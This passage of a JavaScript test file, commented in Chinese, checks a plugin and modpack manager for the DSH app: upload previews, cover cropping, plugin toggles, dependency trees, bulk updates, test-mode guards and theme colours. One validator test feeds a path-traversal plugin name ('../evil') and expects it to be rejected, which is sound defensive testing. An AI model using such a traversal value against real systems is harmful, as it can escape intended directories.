  assert(src.includes('const PAGE_TABS = ["pack", "install", "settings", "market", "manager"]'), '页签白名单')
  assert(src.includes('useEffect(() => { setPageUi("tab", tab) }, [tab])'), '切页签要记下来')
  assert(src.includes('const installDraft = { source:'), '安装页草稿')
  assert(src.includes('installDraft.options = options'), '安装选项要落快照')
  assert(src.includes('installDraft.source = source'), '安装来源要落快照')
  // 上传凭据唯独不保留：离开这一页就请服务端丢掉
  assert(src.includes('api("/upload/token", { token: "" })'), '离开上传页要清凭据')
  assert(!/uploadToken\s*=\s*[^'"]*token/.test(src), '凭据不该落在别处')
})

test("预览：把没上传的包放进社区列表顶部，带「测试预览」标记", () => {
  const cli = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  // 上传页里不再有「模拟卡片」，只留一个把包放进列表的按钮
  assert(!cli.includes('社区里的样子（本地模拟）'), '上传页里不该再画模拟卡片')
  assert(cli.includes('在列表里预览'), '上传页要有「在列表里预览」')
  assert(cli.includes('预览不是在这里看'), '要说明预览发生在社区列表里')
  // 列表顶部那一行 + 显眼标记
  assert(cli.includes('const rows = previewPack ? [previewPack].concat('), '预览条要排在最前')
  assert(cli.includes('这一条只在本机模拟'), '列表顶部要有解释条')
  assert(cli.includes('"测试预览"'), '要有「测试预览」标记')
  assert(cli.includes('测试预览 · 没上传，也没开 PR'), '行里要再说明一次')
  assert(cli.includes('移除预览'), '要能移除预览条')
  assert(cli.includes('onPreview: openPreview'), 'UploadPanel 要把预览包交给列表')
  // 详情页也认得这条预览
  assert(cli.includes('pack.preview ? h(Tag'), '详情页也要标「测试预览」')
})

test("封面：选图后在框里拖拽缩放，只传框里那块；列表与详情用图替换色块", () => {
  const cli = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  // 裁切界面
  assert(cli.includes('const COVER_FRAME = 240'), '要有裁切框')
  assert(cli.includes('onPointerDown: coverDown'), '框里能拖')
  assert(cli.includes('onPointerMove: coverMove'), '拖动实时跟手')
  assert(cli.includes('type: "range"'), '要有缩放滑块')
  assert(cli.includes('const applyCover = () => {'), '要能把框里那块导出来')
  assert(cli.includes('canvas.toDataURL("image/png")'), '导出就只导出框里那块')
  assert(cli.includes('setCoverSize(Number(e.target.value))'), '可选输出规格')
  assert(cli.includes('[256, 512]'), '规格给 256 / 512 两档')
  assert(cli.includes('上传时只传框里这一块'), '要说明只传框选部分')
  // 预览包也要能显示封面（data: 内联）
  assert(cli.includes('if (rel.startsWith("data:image/")) return rel'), '内联封面要能直接用')
  assert(cli.includes('coverImg(pack, 42) || h("div"'), '有封面就用图替换纯色块')
  // 预览包没有版本号时不该出现 vundefined
  assert(cli.includes('pack.version ? h(Tag, null, "v" + pack.version) : null'), '没有版本就不显示版本标签')
})

test("上传改词条：作者改名要在预览与最终清单里都生效", () => {
  const srv = fs.readFileSync(new URL('../index.js', import.meta.url), 'utf8')
  const cli = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  const repack = fs.readFileSync(new URL('../lib/repack.mjs', import.meta.url), 'utf8')
  // 预览接口要把用户改过的作者原样回显（之前只取包里的 manifest.author）
  assert(srv.includes("author: String(body.author || manifest.author || '')"), '预览要把改过的作者回显')
  assert(srv.includes("name: String(body.name || manifest.name"), '名称回显（对照）')
  // 真正写回包内的清单
  assert(repack.includes("['name', 'author', 'description', 'homepage']"), '改词条要能写回作者')
  // 前端提交时把 fields 当 edits 发出去
  assert(cli.includes('edits: fields'), '提交要把改过的词条带上')
  // 预览条与列表里都显示作者
  assert(cli.includes('"作者 " + (pack.author'), '列表行要显示作者')
})

await testAsync("插件管理：按路径装的插件不参与「可更新」，开关状态市场在就写市场那份", async () => {
  const { listManaged, setPluginEnabled, dropPatchEntries, isValidPluginName, isValidVersion, moduleIdOf } = await import('../lib/plugin-manager.mjs')
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'dsh-pm-'))
  try {
    // 一个临时 profile：一个从市场按版本装的、一个按本地路径装的、一个子包
    const mk = (name, version, extra = {}) => {
      const p = path.join(dir, 'node_modules', name)
      fs.mkdirSync(p, { recursive: true })
      fs.writeFileSync(path.join(p, 'package.json'), JSON.stringify({ name, version, ...extra }))
    }
    mk('dsh-market-one', '1.0.0', { dsh: { client: 'client.js' } })
    mk('dsh-local-dev', '0.1.0', { dsh: { client: 'client.js' } })
    mk('dsh-inner-sub', '0.0.1')
    fs.mkdirSync(path.join(dir, '.dsh-market'), { recursive: true })
    fs.writeFileSync(path.join(dir, '.dsh-market', 'state.json'), JSON.stringify({ groups: { 我的组: ['dsh-market-one'] }, groupOrder: ['我的组'], disabled: ['dsh-local-dev'] }))
    fs.writeFileSync(path.join(dir, 'cordis.patch.yml'), "- id: dsh-local-dev\n  config:\n    a: 1\n")
    fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({
      name: 'dsh-profile-test',
      dependencies: { 'dsh-market-one': '^1.0.0', 'dsh-local-dev': 'file:D:/dev/local-plug' },
      dsh: { profile: { bundles: ['dsh-market-one', 'dsh-local-dev'] } },
    }))

    const eq = (actual, expect, msg) => assert(Object.is(actual, expect) || JSON.stringify(actual) === JSON.stringify(expect), msg + '（实际：' + JSON.stringify(actual) + '，期望：' + JSON.stringify(expect) + '）')
    const view = listManaged(dir, {})
    const byName = Object.fromEntries(view.items.map((item) => [item.name, item]))
    eq(view.marketPresent, true, '有 .dsh-market 就算装了市场')
    eq(byName['dsh-local-dev'].installSpec, 'file:D:/dev/local-plug', '要认出「按路径装」的写法')
    eq(byName['dsh-market-one'].installSpec, '', '市场版没有本地路径')
    eq(byName['dsh-local-dev'].hasUpdate, false, '本地路径装的插件不算可更新')
    eq(byName['dsh-local-dev'].enabled, false, '市场停用名单里在，就算停用')
    eq(byName['dsh-market-one'].group, '我的组', '分组取市场那份')
    eq(view.items.length, 3, '三个都列出来（含子包）')
    eq(view.counts.all, 2, '计数只算主插件，子包不进「共 N 个」')
    eq(view.counts.subPackages, 1, '子包数量单独报')

    // 开关：市场在 → 只改市场那份名单，其它键原样留着
    const on = setPluginEnabled(dir, 'dsh-local-dev', true)
    const state = JSON.parse(fs.readFileSync(path.join(dir, '.dsh-market', 'state.json'), 'utf8'))
    eq(state.disabled, [], '启用要从停用名单里去掉')
    eq(state.groups['我的组'], ['dsh-market-one'], '分组不能被写坏')
    eq(on.restartRequired, true, '开关都要重启才生效')

    // 清配置：删掉配置层里这个插件的条目
    const dropped = dropPatchEntries(dir, 'dsh-local-dev')
    eq(dropped.removed, 1, '要删掉一条')
    assert(!fs.readFileSync(path.join(dir, 'cordis.patch.yml'), 'utf8').includes('dsh-local-dev'), '删完不该再出现')

    // 名字/版本白名单
    eq(isValidPluginName('../evil'), false, '带路径的名字不合法')
    eq(isValidPluginName('@scope/name'), true, 'scoped 包要认')
    eq(isValidVersion('1.2.3'), true, '完整 semver 才算')
    eq(isValidVersion('latest'), false, 'latest 不当作版本号')
  } finally {
    fs.rmSync(dir, { recursive: true, force: true })
  }
})

await testAsync("插件树：勾哪个插件看哪个——依赖、版本要求、被谁用都按声明摆出来", async () => {
  const { buildRelations, compatOf, listTreeCandidates } = await import('../lib/plugin-graph.mjs')
  const root = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..')
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'dsh-tree-'))
  try {
    const mk = (name, version, extra = {}) => {
      const p = path.join(dir, 'node_modules', name)
      fs.mkdirSync(p, { recursive: true })
      fs.writeFileSync(path.join(p, 'package.json'), JSON.stringify({ name, version, ...extra }))
    }
    mk('dsh-a', '1.0.0', { dsh: { client: 'client.js' }, dependencies: { 'dsh-b': '^2.0.0' }, peerDependencies: { '@deepseek-ai/dsh': '^9.0.0' } })
    mk('dsh-b', '1.0.0', { dsh: { client: 'client.js' } })
    mk('not-a-plugin', '3.0.0', {})
    fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ name: 'dsh-profile-tree', dependencies: { 'dsh-a': '^1.0.0', 'dsh-b': '^1.0.0' } }))

    const view = buildRelations(root, dir, {}, ['dsh-a'])
    const byId = Object.fromEntries(view.nodes.map((node) => [node.id, node]))
    assert(byId['plugin:dsh-a'], '勾中的插件就是根')
    assert(view.roots[0] === 'plugin:dsh-a', '根列表要跟勾选一致')
    assert(byId['dep:dsh-b'], '声明的依赖要作为节点出现')
    assert(byId['dep:dsh-b'].compat === 'warn', '声明 ^2.0.0 但装的是 1.0.0，要标可能不兼容')
    assert(byId['peer:@deepseek-ai/dsh'], 'peerDependencies 也要展开')
    assert(byId['peer:@deepseek-ai/dsh'].compat === 'unknown', '本机没装 @deepseek-ai/dsh 就标「看不出来」，不能装懂')
    assert(!byId['plugin:not-a-plugin'], '不带 dsh 声明的普通包不该混进插件树')

    const reverse = buildRelations(root, dir, {}, ['dsh-b'])
    const back = Object.fromEntries(reverse.nodes.map((node) => [node.id, node]))
    assert(back['user:dsh-a'], '谁在用它（被依赖）也要能看见')
    assert(back['user:dsh-a'].compat === 'warn', '用它的那个插件要求 ^2.0.0，本机是 1.0.0，要标出来')

    // 兼容性视图已经删掉：不兼容直接在节点上画红斜线，所以这里只校验「判定本身还在」
    assert(view.counts.warn >= 1, '关系树里要统计出对不上版本要求的条目')
    assert(view.nodes.every((node) => node.compat === 'ok' || node.compat === 'warn' || node.compat === 'unknown'), '每个节点都要带一个判定')

    const market = { plugins: [{ name: 'dsh-market-x', title: '市场里的 X', version: '1.0.0', category: '实用功能' }, { name: 'dsh-a', version: '1.0.0' }] }
    const cand = listTreeCandidates(root, dir, {}, market)
    const names = cand.items.map((item) => item.name)
    assert(names.includes('dsh-market-x'), '市场里支持的插件要能被勾选')
    assert(names.filter((name) => name === 'dsh-a').length === 1, '已装的不该在候选里重复出现')
    assert(cand.items.find((item) => item.name === 'dsh-market-x').installed === false, '没装的要标成没装')
  } finally {
    fs.rmSync(dir, { recursive: true, force: true })
  }
})

test("一键更新：停用的与按路径装的不进批量，图标只从已装插件的包里读", () => {
  const srv = fs.readFileSync(new URL('../index.js', import.meta.url), 'utf8')
  const cli = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  const lib = fs.readFileSync(new URL('../lib/plugin-manager.mjs', import.meta.url), 'utf8')
  assert(lib.includes('export function updatableItems'), '要有一个「谁能进一键更新」的判定')
  assert(lib.includes('item.hasUpdate && !item.installSpec && item.enabled !== false'), '可更新 + 没按路径装 + 启用中，三条缺一不可')
  assert(lib.includes('export function pluginIcon'), '图标要从插件的包里读')
  assert(lib.includes('ICON_MAX'), '图标要有体积上限')
  assert(srv.includes("route('/dsh-modpack-kit/api/plugins/icon'"), '要有图标接口')
  assert(srv.includes("route('/dsh-modpack-kit/api/plugins/update-all'"), '要有一键更新接口')
  assert(srv.includes("createJob('update'"), '一键更新要进任务队列（进度走悬浮窗）')
  assert(cli.includes('一键更新 (" + bulkReady.length + ")'), '界面上要有一键更新与数量')
  assert(cli.includes('bulkSkipped'), '要说明这次不动哪些（停用 / 按路径装）')
  assert(cli.includes('/plugins/icon?name='), '行首图标要问 /plugins/icon')
  assert(cli.includes('setZoomIcon'), '点图标要看大图')
  assert(cli.includes('objectFit: "cover"'), '图标按原比例裁切显示')
})

await testAsync('测试模式：所有写本机 / 联网的入口都只演流程，进度照样走', async () => {
  assert(testModeOn({ testMode: true }), 'config.testMode 为 true 时算开着')
  assert(!testModeOn({}), '默认关着')
  assert(!testModeOn({ testMode: 'yes' }), '只认真布尔 true')
  assert(testNote('打包').includes('测试模式'), 'note 要写明是测试模式')
  assert(testStepsFor('pack').length >= 3, '打包要有几步可演')
  assert(testStepsFor('没这个').length >= 1, '不认识的类型也要有兜底步骤')

  const job = { status: 'running', pct: 0, note: '', data: {} }
  await playTestJob(job, testStepsFor('install'), { action: '安装', data: { manifest: { name: 'x' } } })
  assertEqual(job.status, 'done', '演完要 done，不能留 running')
  assertEqual(job.pct, 100, '演完 pct 到 100')
  assertEqual(job.data.test, true, '结果要标 test')
  assertEqual(job.data.manifest.name, 'x', '额外数据要并进去')
  assert(job.steps.every((step) => step.state === 'done'), '每一步都要标 done')
  assert(job.note.includes('测试模式'), 'finished note 要提测试模式')

  const cancelled = { status: 'running', pct: 0, note: '', data: {}, cancelled: true }
  await playTestJob(cancelled, testStepsFor('update'), { action: '更新', cancelled: () => true })
  assertEqual(cancelled.status, 'cancelled', '点取消要能中途停')

  // 源码级：守卫要真的接在写本机 / 联网的入口上
  const indexText = fs.readFileSync(new URL('../index.js', import.meta.url), 'utf8')
  const guards = (indexText.match(/testModeOn\(config\)/gu) || []).length
  assert(guards >= 8, '测试模式守卫至少要覆盖 8 个入口，现在只有 ' + guards)
  for (const route of ['download', 'save', 'packs/remove', 'plugin/install', 'plugins/toggle', 'plugins/update-all', 'plugins/reinstall']) {
    assert(indexText.includes("route('/dsh-modpack-kit/api/" + route + "'"), '路由 ' + route + ' 应该在 index.js 里')
  }
  const clientText = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  assert(clientText.includes('"测试模式" + (cfg.testMode === true ? "（已开启）" : "")'), '设置页要有测试模式的标题态')
  assert(clientText.includes('patch({ testMode: v })'), '开关要能写回设置')
  assert(clientText.includes('所有操作只走流程'), '开关文案要说清是只走流程')
})

// —— 配色可读性：浅底黑字、深底白字 ——
{
  const forestVars = themeVars(themeOf({ themeId: 'forest' }))
  const forest = themeVars(themeOf({ themeId: 'forest' }))
  const dusk = themeVars(themeOf({ themeId: 'dusk' }))
  assert(forestVars['--mp-on-primary'] === '#ffffff', '墨绿底要配白字')
  assert(forest['--mp-on-accent'] === '#1b1d21', '琥珀这种浅色底要配黑字，不能白字糊住')
  assert(dusk['--mp-on-accent'] === '#1b1d21', '樱粉也是浅色底，要黑字')
  assert(readableOn('#ffffff') === '#1b1d21' && readableOn('#000000') === '#ffffff', 'readableOn 两头要正确')
  for (const id of ['forest', 'mist', 'dusk']) {
    const vars = themeVars(themeOf({ themeId: id }))
    assert(/^#[0-9a-f]{6}$/u.test(vars['--mp-accent-strong']), id + ' 要有 accent-strong（浅底上的深一档强调色）')
  }
  const root = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..')
  const cli = fs.readFileSync(path.join(root, 'client.js'), 'utf8')
  assert(cli.includes('const readableOn = (hex) =>'), '客户端要自己算一份可读前景色（宿主回包没有 theme 时也能用）')
  assert(cli.includes('var(--mp-on-primary, #fff)'), '主按钮/标题带上的字要用 --mp-on-primary')
  results.push(['ok', '配色可读性：深底白字、浅底黑字，accent-strong 有定义', ''])
}

// —— 文案：界面风格只说「新版」，原生预设讲清楚黑 / 白跟着系统 ——
{
  const root = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..')
  const cli = fs.readFileSync(path.join(root, 'client.js'), 'utf8')
  assert(cli.includes('title: "新版"'), '界面风格卡标题就写「新版」，不再写死蓝白')
  assert(!cli.includes('新版（蓝白）'), '不该再出现「新版（蓝白）」这种把配色调死的写法')
  assert(cli.includes('跟着系统的夜间 / 白天走'), '「跟 DSH 原生」要说明黑 / 白跟着系统夜间白天')
  assert(cli.includes('var(--mp-primary, #1B7BE8)'), '新版卡的色带要跟着当前主题走，而不是固定蓝')
  results.push(['ok', '文案：界面风格叫「新版」，原生预设说明黑白跟系统走', ''])
}

// —— 标注总表与源码同步（docs/ANNOTATIONS.md 不能是旧的）——
{
  const { renderAnnotations } = await import('../dev/tools/annotations.mjs')
  const root = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..')
  const collected = collectAnnotations(root)
  assert(collected.missing.length === 0, '源码里不能有漏标的文件：' + collected.missing.join('、'))
  const target = path.join(root, 'docs', 'ANNOTATIONS.md')
  const fresh = renderAnnotations(collected)
  if (fs.existsSync(target)) {
    const old = fs.readFileSync(target, 'utf8')
    assert(old === fresh, 'docs/ANNOTATIONS.md 过期了，跑一次 dev/tools/annotations.mjs')
  }
  results.push(['ok', '代码标注：' + collected.counts.annotated + ' 个文件都标了，总表与源码一致', ''])
}

// —— 宿主没给主题时，客户端要自己按 config 把颜色铺上（否则要等点一次设置才生效）——
{
  const root = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..')
  const cli = fs.readFileSync(path.join(root, 'client.js'), 'utf8')
  assert(cli.includes('const configTheme = (status && status.config) ? localTheme(status.config) : null'), '老宿主没有 status.theme 时要退回按 config 算一份')
  assert(cli.includes('(live && live.theme) || (status && status.theme) || configTheme'), '主题取值优先级：live > status.theme > 自己算')
  results.push(['ok', '主题：宿主没给变量也能铺上（不用先点一次设置）', ''])
}

// —— 暗色宿主下的白卡片：文字必须是暗的，不能继承宿主的白字 ——
{
  const { renderPage } = await import('../dev/tools/ui-preview.mjs')
  const root = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..')
  const cfg = { uiStyle: 'new', themeId: 'dusk', themePrimary: '', themeAccent: '', testMode: false }
  const status = { config: cfg, theme: null, themePresets: [], uiStyle: 'new', subplugins: [], placements: { sidebar: true, settings: true, plugins: true }, paths: { profile: 'p', packs: 'p', state: 'p' }, groups: { groups: [], ungrouped: 0 }, installed: [] }
  const html = renderPage({ panel: 'SettingsPanel', props: { status, onOpenTree: () => {} }, themeId: 'dusk', hostDark: true })
  assert(html.includes('color:var(--mp-text'), '卡片里的正文与标题要显式用 --mp-text（暗色宿主下才不是白字压白底）')
  assert(!html.includes('color:inherit'), '预设卡 / 风格卡不该再用 color:inherit')
  const titleIndex = html.indexOf('暮紫 + 樱粉')
  assert(titleIndex > 0, '渲染里要有预设名')
  results.push(['ok', '暗色宿主：白卡片上的标题用 --mp-text，不再是继承来的白字', ''])
}

// —— 切换风格 / 配色后，设置页自己要按新值重画（不能还读挂载时的 status）——
{
  const root = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..')
  const cli = fs.readFileSync(path.join(root, 'client.js'), 'utf8')
  assert(/const classicUiNow = \(\(\(liveTheme\.value && liveTheme\.value\.uiStyle\)/u.test(cli), '设置页的经典判定要读 live，切换后卡片样式才能当场变')
  assert(cli.includes('(liveTheme.value && liveTheme.value.theme) || localTheme(cfg)'), '配色块的高亮要跟着 live 主题走')
  assert(!/const classicUiNow = \(props\.status && props\.status\.uiStyle\)/u.test(cli), '不要再只读 status.uiStyle')
  results.push(['ok', '切换风格/配色后设置页按新值重画（不再读挂载时的 status）', ''])
}

// —— 表单控件（select / input / 行内按钮）不能继承宿主的字色：暗色宿主下会变成白字压浅底 ——
{
  const root = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..')
  const cli = fs.readFileSync(path.join(root, 'client.js'), 'utf8')
  assert(!cli.includes('color: "inherit"'), '表单控件与行内按钮的字体颜色要显式用主题色，不能继承')
  results.push(['ok', '表单控件不继承宿主字色（暗色宿主下可读）', ''])
}

// —— 「跟 DSH 原生」不是不给颜色，而是把 --mp-* 全指到宿主变量上；少映射一个就会漏一块透明/糊字 ——
{
  const { loadClientModule } = await import('../dev/tools/ui-preview.mjs')
  const mod = loadClientModule()
  const map = mod.HOST_VARS || {}
  const need = ['--mp-primary', '--mp-accent', '--mp-accent-soft', '--mp-line', '--mp-hover', '--mp-text', '--mp-muted', '--mp-card', '--mp-card-soft', '--mp-page', '--mp-header']
  for (const key of ['--mp-card', '--mp-page', '--mp-card-soft', '--mp-header']) assert(map[key].includes('var(--dsw-alias-'), key + ' 要指向宿主变量')
  for (const key of need) assert(typeof map[key] === 'string' && map[key].trim(), '原生模式要把 ' + key + ' 指到宿主变量')
  assert(/var\(--dsw-alias-(card-fill|bg-layer-1)\)/u.test(map['--mp-card']), '原生模式的卡片底要用宿主不透明的卡片底（card-fill / layer-1），壁纸下也是实底')
  results.push(['ok', '原生模式：' + Object.keys(map).length + ' 个令牌全指到宿主变量，卡片是实底', ''])
}

// —— 宿主变量名必须真存在（写错就静默透明），用 app.asar 里那批名字兜住 ——
{
  const root = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..')
  const cli = fs.readFileSync(path.join(root, 'client.js'), 'utf8')
  const known = new Set(['bg-base', 'bg-layer-1', 'bg-layer-2', 'bg-layer-3', 'card-fill', 'brand-primary', 'label-primary', 'label-secondary', 'label-tertiary', 'label-caption', 'label-primary-inverted', 'border-l2', 'border-l3', 'interactive-bg-hover', 'state-success-primary', 'state-warn-primary', 'state-error-primary'])
  const used = new Set([...cli.matchAll(/--dsw-alias-([a-zA-Z0-9-]+)/gu)].map((m) => m[1].replace(/-+$/u, '')))
  for (const name of used) assert(known.has(name), '用了宿主的 ' + name + '，但这个变量名要确认在 app.asar 里真存在')
  results.push(['ok', '宿主变量名都在白名单里（' + used.size + ' 个）', ''])
}

await testAsync("插件树：勾中的插件要摊开自己的前置条件，长名字中间省略不糊成一片", async () => {
  const { buildRelations, listTreeCandidates } = await import('../lib/plugin-graph.mjs')
  const root = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..')
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'dsh-tree-pre-'))
  try {
    const mk = (name, version, extra = {}) => {
      const target = path.join(dir, 'node_modules', name)
      fs.mkdirSync(target, { recursive: true })
      fs.writeFileSync(path.join(target, 'package.json'), JSON.stringify({ name, version, ...extra }))
    }
    mk('dsh-x', '1.2.3', {
      dependencies: { 'dsh-y': '^2.0.0', 'dsh-gone': '^1.0.0' },
      peerDependencies: { '@deepseek-ai/dsh-host': '>=0.1.5-rc.1', 'some-peer-pkg': '^1.0.0' },
    })
    mk('dsh-y', '1.0.0')
    const rel = buildRelations(root, dir, {}, ['dsh-x'])
    const node = rel.nodes.find((item) => item.id === 'plugin:dsh-x')
    assertEqual(Boolean(node), true, '勾中的插件要有根节点')
    assertEqual((node.requires || []).length, 4, '根节点要列全前置：2 个依赖 + 2 条版本要求')
    assertEqual(String(node.requiresText).startsWith('前置 4 项'), true, '根节点写「前置 N 项」：' + node.requiresText)
    assertEqual(String(node.requiresText).includes('自带依赖 2'), true, '普通依赖按「自带」归类：' + node.requiresText)
    assertEqual((node.missingRequires || []).includes('dsh-gone'), false, '插件自己的普通依赖不算缺（它自带）')
    assertEqual((node.missingRequires || []).includes('some-peer-pkg'), true, '真正缺的是版本要求那条')
    assertEqual((node.missingRequires || []).includes('@deepseek-ai/dsh-host'), false, '@deepseek-ai/* 是宿主提供的，不算缺')
    assertEqual(String(node.detail['前置条件']).includes('自带依赖 dsh-gone'), true, '详情里逐条列前置')
    assertEqual(String(node.detail['前置条件']).includes('>=0.1.5-rc.1'), true, '版本要求也要列')
    const row = listTreeCandidates(root, dir, {}, null).items.find((item) => item.name === 'dsh-x')
    assertEqual(row && row.requires, 4, '候选清单要带「前置几项」（两条依赖 + 两条版本要求）')
    assertEqual(row && row.missing, 1, '候选清单要带「缺几项」（只有版本要求算缺）')
  } finally {
    fs.rmSync(dir, { recursive: true, force: true })
  }
  const cli = fs.readFileSync(path.join(root, 'client.js'), 'utf8')
  assertEqual(cli.includes('function treeLayout(nodes, edges, roots)'), true, '布局要按关系方向分列（前置 / 勾中的 / 被用）')
  assertEqual(cli.includes('const layout = treeLayout(shownNodes, shownEdges, rootIds)'), true, '布局只拿「折叠后可见」的节点和边去摆')
  // 接口列在 0.3.1 之后的整理里被整体删掉（主人判定纯噪音）：树里不该再有 route 节点或开关
  assertEqual(cli.includes('showRoutes'), false, '接口开关要彻底删掉')
  assertEqual(cli.includes('hideRoutes'), false, '接口过滤逻辑要一起删掉')
  assertEqual(fs.readFileSync(path.join(root, 'lib', 'plugin-graph.mjs'), 'utf8').includes("kind: 'route'"), false, '服务端不再产出接口节点')
  assertEqual(cli.includes('const hideUsers = !showUsers && !query.trim()'), true, '后置关系要能一键收起')
  assertEqual(cli.includes('显示后置 ✓'), true, '头部要有「显示后置」开关')
  const graphSrc = fs.readFileSync(path.join(root, 'lib', 'plugin-graph.mjs'), 'utf8')
  assertEqual(graphSrc.includes('后置插件:'), true, '根节点详情里要写清「谁依赖它」')
  assertEqual(graphSrc.includes('自己的普通依赖'), true, '普通依赖说明它是插件自带的，不算缺')
  assertEqual(graphSrc.includes('随插件自带'), true, '自带依赖要标出来')
  assertEqual(cli.includes('function treeEllipsis(text, max)'), true, '长名字要中间省略')
  assertEqual(cli.includes('const TREE_WRAP = 9'), true, '一列太长要折成并排的多列')
  assertEqual(cli.includes('x += TREE_NODE_W'), true, '列坐标只由累加器推：每放完一竖条 x += 节点宽')
  assertEqual(cli.includes('x += TREE_GAP_X'), true, '换语义列时再加一次列距')
  assertEqual(cli.includes('x += TREE_WRAP_GAP'), true, '同列折出来的竖条只加很小的折列距')
  assertEqual(cli.includes('const TREE_ROW = TREE_NODE_H + 30'), true, '行距由节点高推出来，必须大于节点高')
  assertEqual(cli.includes('const linkOn = !pinned.length || (related.has(edge.from) && related.has(edge.to))'), true, '钉住时要判断这条线两头是否都相关')
  assertEqual(cli.includes('strokeOpacity: linkOn ? 1 : 0.2'), true, '钉住时不相关的连线是半透明，跟节点一个力度')
  assertEqual(cli.includes('function treeHue(text)'), true, '连线的颜色要由节点 id 稳定折出来')
  assertEqual(cli.includes('function treeLinkColors(edges, night)'), true, '同一个节点出去的线要同色，且彼此拉得开')
  assertEqual(cli.includes('const linkColor = linkColors.get(String(edge.from))'), true, '按「要求方」上色')
  assertEqual(cli.includes('function treePalette(night)'), true, '两套配色要集中在一个函数里')
  assertEqual(cli.includes('nodeFill: "#1D2126"'), true, '夜间模式节点底要变深')
  assertEqual(cli.includes('const canvasBg = palette.canvasBg'), true, '画布底色跟着调色板走')
  assertEqual(cli.includes('const [night, setNight] = useState(initial.night !== false)'), true, '夜间模式默认开，但开关要留着')
  // 可选版本要求（peerDependenciesMeta.optional）不能算「缺前置」，否则 cc-safety-net 这种写两条可选 peer 的会被误报「缺 2」
  assertEqual(graphSrc.includes('optional: Boolean((record.peerMeta || {})[peerName]'), true, '要把可选版本要求标出来')
  assertEqual(graphSrc.includes("item.kind === 'peer' && !item.installed && !item.optional"), true, '缺失只算必需的版本要求')
  assertEqual(graphSrc.includes('item.peerMeta && item.peerMeta[name] && item.peerMeta[name].optional'), true, '候选行的缺失也要跳过可选')
  assertEqual(cli.includes('night ? "夜间模式：开" : "夜间模式：关"'), true, '夜间开关按钮要在，文案随状态变')
  assertEqual(cli.includes('const ink = palette.ink'), true, '字色跟着调色板走')
  assertEqual(cli.includes('const nodeFill = palette.nodeFill'), true, '节点底色跟着调色板走')
  assertEqual(cli.includes('const palette = treePalette(night)'), true, '组件里要用同一份调色板')
  // 头部按钮曾经漏掉：关闭键用的是宿主 btn，夜间底上几乎看不见；相关性按钮也是多余的
  assertEqual(cli.includes('onClick: props.onClose } }, "关闭")') || cli.includes('fontWeight: 600 }, onClick: props.onClose }, "关闭")'), true, '关闭键要用我们自己那套颜色')
  assertEqual(cli.includes('style: btn, onClick: props.onClose'), false, '关闭键不许再用宿主 btn（夜间看不见）')
  // 兼容性按钮已经删掉：不兼容改成节点上的红斜线 + 悬停说明
  assertEqual(cli.includes('setKind(kind === "compat"'), false, '兼容性视图的切换要彻底删掉')
  assertEqual(cli.includes('node.compat === "warn"'), true, '不兼容的节点要单独画标记')
  assertEqual(cli.includes('stroke: "var(--mp-danger, #E2554F)", strokeWidth: 2.4'), true, '红斜线要真的画出来（用 danger 令牌）')
  // 斜线要压在节点底色之上、文字之下：先 rect 再 line 再 text，否则字被红线盖住
  assertEqual(cli.indexOf('h("line", { x1: 6, y1: TREE_NODE_H - 6') > cli.indexOf('h("rect", { width: TREE_NODE_W, height: TREE_NODE_H, rx: 9'), true, '红斜线画在节点底之上')
  assertEqual(cli.indexOf('h("line", { x1: 6, y1: TREE_NODE_H - 6') < cli.indexOf('h("text", { x: 12, y: 21'), true, '红斜线画在文字之下（文字要能读）')
  // 夜间开关：主人要能自己切，切了也要能记住，两套底色都得能看
  assertEqual(cli.includes('const [night, setNight] = useState(initial.night !== false)'), true, '夜间模式要有开关，默认开')
  assertEqual(cli.includes('夜间模式：开" : "夜间模式：关'), true, '按钮文案要像开关')
  assertEqual(cli.includes('linesOnTop, night }'), true, '夜间开关要记住（关掉再开还在）')
  assertEqual(cli.includes('}, "相关性"),'), false, '相关性按钮要去掉（这棵树本来就是相关性视图）')
  assertEqual(cli.includes('const H = night ? { ...hint, color: inkSoft }'), true, '夜间提示文字要换色，别用白底那套')
  assertEqual(cli.includes('const TREE_GAP_X = 56'), true, '列距单独给一个值，必须大于节点宽')
  // 同列太多要折成「错高穿插」的并排竖条：折列距 236（208 + 28）、换语义列 264（208 + 56）
  // 勾选上限要在界面上写清楚，到顶后未勾的置灰并标「已满」
  assertEqual(cli.includes('const PICK_LIMIT = 12'), true, '勾选上限用常量，别散落魔法数字')
  assertEqual(cli.includes('"已勾 " + picked.length + " / 上限 " + PICK_LIMIT'), true, '左栏标题要写「已勾 N / 上限 12」')
  assertEqual(cli.includes('disabled: blocked'), true, '到上限后未勾的不能再勾')
  assertEqual(cli.includes('"已满"'), true, '到上限后在候选行标「已满」')
  // 右侧详情要能单独关掉，不用关整个浮层
  assertEqual(cli.includes('"aria-label": "关掉详情"'), true, '详情块要有独立关闭图标')
  assertEqual(cli.includes('setActive(null)'), true, '点关闭图标要清掉选中的节点')
  assertEqual(cli.includes('const TREE_WRAP_GAP = 28'), true, '折列间距要单独给值（28，加节点宽=236）')
  assertEqual(cli.includes('const TREE_WRAP_STAGGER = 30'), true, '折列要逐条错开半个行距')
  assertEqual(cli.includes('const offsetY = inCol * TREE_WRAP_STAGGER'), true, '错高按第几条折列算')

  assertEqual(cli.includes('treeEllipsis(node.label, 24)'), true, '节点标题用中间省略')
  // 附属小插件要单独一列，否则会跟「被谁用」挤在同一列互相压住
  assertEqual(cli.includes('subplugin: 3'), true, '附属小插件用第 3 列')
  // 本插件自己不进候选清单
